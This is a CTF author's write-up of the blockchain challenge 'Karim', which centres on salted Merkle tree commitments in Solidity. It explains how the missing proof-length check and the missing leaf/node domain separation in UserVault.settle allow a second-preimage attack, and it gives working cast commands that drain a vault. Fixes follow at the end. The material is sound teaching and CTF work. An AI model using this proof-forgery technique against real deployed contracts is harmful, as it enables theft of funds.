---
title: "Karim"
date: 2026-12-15T14:30:00+01:00
draft: false
author: "Koyphshi"
description: "a blockchain challenge i made about merkle tree commitments"
categories: ["Blockchain"]
tags: ["merkle-tree", "commitments", "solidity", "evm", "ctf", "alphactf"]
math: true
toc:
  enable: true
  auto: true
code:
  copy: true
  maxShownLines: 50
---

a blockchain challenge i made about merkle tree commitments

<!--more-->

{{< admonition type="info" title="Challenge Info" open="true" >}}
- **Event**: AlphaCTF 2k26
- **Challenge**: Karim
- **Category**: Blockchain
{{< /admonition >}}

if you want to try solving the challenge locally check : [koyphshii/commitment-schemes-lab](https://github.com/koyphshii/commitment-schemes-lab)

<img src="karim-banner.webp" alt="Karim challenge" width="434" />

NOTE : if you don't have experience with hash commitments check my article https://koyphshii.github.io/moon-math/part-1-hash-and-merkle/ or https://rareskills.io/post/pedersen-commitment by the goated rareskills book (start reading from the `Traditional commitments` title )
## The Idea

as we know in merkle trees (and other variants like Merkle-Patricia trie) the data can be stored plainly in the leaves, example :

![Plain Merkle tree](plain-merkle-tree.webp)

ethereum world state is kind of stored similarly to this meaning the leaves data are public, that is not a problem since ethereum is a public blockchain by design

the challenge idea is that we have a merkle tree stored off-chain where each leaf represents a single user where M is how much they owe in ether, here the merkle tree stores M hashed with a salt instead of storing it plainly :

![Salted Merkle tree](salted-merkle-tree.webp)

after that we copy the whole tree into a smart contract i called in this challenge the creditor, each user is represented as one smart contract (`users[0]`, `users[1]`, ..., `users[7]`), these contracts do the verification logic

this design can help to store data privately off-chain and only keep the hashes on-chain

now as each user owes the creditor contract M ether, the creditor sends a proof that this M value is stored in that specific leaf. for example `users[i]` verifies the proof against `USER_INDEX = i` (so `users[0]` verifies index `0`, `users[1]` verifies index `1`, etc.), and after the verification is done it sends the money to whatever address the call specified.

talking more formally we call the creditor contract the prover that opens elements of the vector commitment stored off-chain to claim the money the users owe it, the verifier contracts check the opening and send the money they owe

## The Contracts

now knowing what this challenge is about lets tackle the files :

`Setup.sol:`

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "./Creditor.sol";
import "./UserVault.sol";
import "./Challenge.sol";

contract Setup {
    Creditor public creditor;
    Challenge public challenge;
    UserVault[8] public users;

    constructor(bytes32[8] memory _saltedLeaves) payable {
        require(msg.value == 800 ether, "need 800 ETH to fund 8 vaults");

        creditor = new Creditor(msg.sender, _saltedLeaves);
        bytes32 root = creditor.ROOT();

        challenge = new Challenge();
        for (uint256 i = 0; i < 8; i++) {
            users[i] = new UserVault{value: 100 ether}(root, i);
        }
    }

    function isSolved() external view returns (bool) {
        return address(challenge).balance >= 50 ether;
    }
}
```

this is where the challenge gets created, as you can see from :
`creditor = new Creditor(msg.sender, _saltedLeaves);`

here the hash merkle tree gets copied into the creditor contract so that it can later generate proofs and each user contract is created with the correct root stored, here the root is the commitment

the challenge gets solved if the player gets at least `50 ether` into the empty `Challenge` contract (`address(challenge).balance >= 50 ether`)

from inside `Creditor.sol` this is how it sends the proofs to the users :

```solidity
    function collectDebt(
        UserVault vault,
        uint256 amount,
        bytes32 salt,
        bytes32[] calldata siblings
    ) external {
        require(msg.sender == OWNER, "only owner");
        vault.settle(amount, salt, siblings, payable(address(this)));
    }

    receive() external payable {}
}
```

and the user contracts do the verification inside the `settle` function which we will talk about later

## The Vulnerability

now thinking about breaking the challenge, we need to provide valid openings to the verifier contracts while setting `address payable recipient` to the `Challenge` contract address, this shouldn't be possible because the challenge design idea is that the original data (unhashed) only exists off-chain and we can't provide a valid opening for a leaf without a correct couple `(M, s)`

but wait! remember that every transaction that happens is public, so if the creditor already claimed one of the users ether we can read the opening and recover the message and the salt (or what gets called the randomness opening hint)

for example if the creditor claimed `users[0]` the transaction will call the function `collectDebt` we talked about before and the opening will include this pair :

![Merkle opening pair](opening-pair.webp)

## Interacting with the Challenge

we provided the teams dynamic instancing where they can spawn anvil instances :

![Spawning challenge instance](spawn-instance.webp)

now that we have the rpc endpoint we first learn the deploy script address (the one that creates the setup.sol) :

![Checking deploy transaction](deploy-tx-1.webp)
![Deployer address](deploy-tx-2.webp)


its address is `0x24F671d3D6f712CE35B32c70095d4b3664798F14`

in anvil each transaction gets registered in a separate block, now knowing that the first one should be the one calling setup.sol lets check the transaction in the second block 

![Block 2 transaction](block2-tx.webp)

![Block 2 transaction details](block2-details.webp)

notice that the address making the call here is the same deploy script from before
and the address getting called is actually the creditor :

![Creditor contract address](creditor-address.webp)

this means the deploy script after deploying the setup (and the setup deployed the creditor and copied the tree) it called the creditor, the suspected behavior is that it claimed one of the users money aka called `collectDebt`, now lets check the call details :

![Decoded collectDebt calldata](collect-debt-decoded.webp)

we check which user has been called :

![Identifying the called user vault](called-user.webp)

this means the creditor took money from the very first leaf successfully, but check the verification function inside the user vault :

![UserVault settle function](user-vault-settle.webp)

we can't claim any money from this user or do anything to him 

 <img src="reaction.webp" alt="Reaction" width="189" />


but we can work with the data we got from this call, remember the tree :

![Recovered Merkle tree values](recovered-tree.webp)

this is what we learned from the call, if you check the settle function that did the verification, when reading about the verification of the opening in merkle commitments for a correct implementation you will notice that there is a warning from **OpenZeppelin** concerning the length of the leaf data :

![OpenZeppelin MerkleProof leaf length warning](oz-warning.webp)

Since in our code `uint256` + `bytes32` is **64 bytes** and `bytes32` + `bytes32` is also **64 bytes**, an internal node's two 32-byte children have the exact same byte layout as `(amount, salt)`, and without a depth check (`siblings.length == 3`) or a domain prefix, `UserVault` happily accepts an internal node as a leaf

This introduces a well known attack called the **Second Preimage Attack on Merkle Trees**, you can learn in detail how this attack works from : https://rareskills.io/post/merkle-tree-second-preimage-attack

## Exploiting the Challenge

now lets apply this directly to `UserVault.settle`:

```solidity
bytes32 current = keccak256(abi.encodePacked(amount, salt));

uint256 idx = USER_INDEX;
for (uint256 i = 0; i < siblings.length; i++) {
    if (idx % 2 == 0) {
        current = keccak256(abi.encodePacked(current, siblings[i]));
    } else {
        current = keccak256(abi.encodePacked(siblings[i], current));
    }
    idx >>= 1;
}

require(current == ROOT, "invalid proof");
```

notice two things in `settle`:
1. there is no check on `siblings.length` (the tree has 8 leaves so a real proof should always have length `3`, but the contract accepts any length).
2. `Creditor` stores the whole tree publicly on-chain (`leaves`, `level1`, `level2`, `ROOT`), and we already saw how each internal node is built:
   - `level1[i] = keccak256(abi.encodePacked(leaves[2*i], leaves[2*i + 1]))`
   - `level2[i] = keccak256(abi.encodePacked(level1[2*i], level1[2*i + 1]))`
   - `ROOT = keccak256(abi.encodePacked(level2[0], level2[1]))`

because `keccak256(abi.encodePacked(amount, salt))` hashes 64 bytes (`uint256` + `bytes32`) in the exact same way as two child nodes (`bytes32` + `bytes32`), we can forge a shortened proof by feeding any internal node's children as `(amount, salt)`:

- **1-sibling proof**: pass `amount = uint256(level1[0])`, `salt = level1[1]`, and `siblings = [level2[1]]`.
  - `current` starts as `keccak256(level1[0], level1[1]) = level2[0]`.
  - in the loop (`i = 0`), as long as we pick any unsettled vault with an even `USER_INDEX` (`idx % 2 == 0`, like `users[2]`, `users[4]`, or `users[6]`), it hashes `keccak256(level2[0], level2[1]) = ROOT`.
- **0-sibling proof (even shorter)**: pass `amount = uint256(level2[0])`, `salt = level2[1]`, and `siblings = []`.
  - `current` immediately evaluates to `keccak256(level2[0], level2[1]) = ROOT`, the loop doesn't even run, and it works on **any** unsettled vault.

one last detail: since `amount` is a 32-byte hash cast to `uint256`, it will be a massive number (way bigger than `100 ether`). normally that would make a transfer revert, but look at lines 37-39 of `UserVault.sol`:

```solidity
uint256 payout = amount > address(this).balance
    ? address(this).balance
    : amount;

(bool ok, ) = recipient.call{value: payout}("");
```

the vault caps `payout` at its own balance (`100 ether`) and sends all `100 ether` straight to whatever `recipient` we pass. since `Setup.isSolved()` only requires `address(challenge).balance >= 50 ether`, a single call to `settle` with `recipient = challenge` solves the challenge.

### Running the Exploit

using `cast`, we read `creditor`, `challenge`, an unsettled vault (for example `users[2]`), and the two `level2` nodes from `Creditor`:

```fish
set CREDITOR (cast call $SETUP "creditor()(address)" --rpc-url $RPC)
set CHALLENGE (cast call $SETUP "challenge()(address)" --rpc-url $RPC)
set VAULT (cast call $SETUP "users(uint256)(address)" 2 --rpc-url $RPC)

set L2_0 (cast call $CREDITOR "level2(uint256)(bytes32)" 0 --rpc-url $RPC)
set L2_1 (cast call $CREDITOR "level2(uint256)(bytes32)" 1 --rpc-url $RPC)
```

now we call `settle` on `users[2]` with `amount = $L2_0`, `salt = $L2_1`, an empty proof `[]`, and `recipient = $CHALLENGE`:

```fish
cast send $VAULT \
  "settle(uint256,bytes32,bytes32[],address)" \
  $L2_0 $L2_1 "[]" $CHALLENGE \
  --private-key $PK --rpc-url $RPC
```

finally, verify that the challenge is solved:

```fish
cast call $SETUP "isSolved()(bool)" --rpc-url $RPC
# true
```

## How to Fix It

to prevent this attack in `UserVault.sol`, apply both fixes:

1. **Enforce the expected tree depth**: `require(siblings.length == 3, "invalid proof length");`
2. **Domain separation (RFC 6962 style)** or **double hashing (OpenZeppelin style)**: prefix leaves with `0x00` and internal nodes with `0x01` before hashing (`keccak256(abi.encodePacked(bytes1(0x00), amount, salt))` vs `keccak256(abi.encodePacked(bytes1(0x01), left, right))`), so an internal node can never be accepted as a leaf.
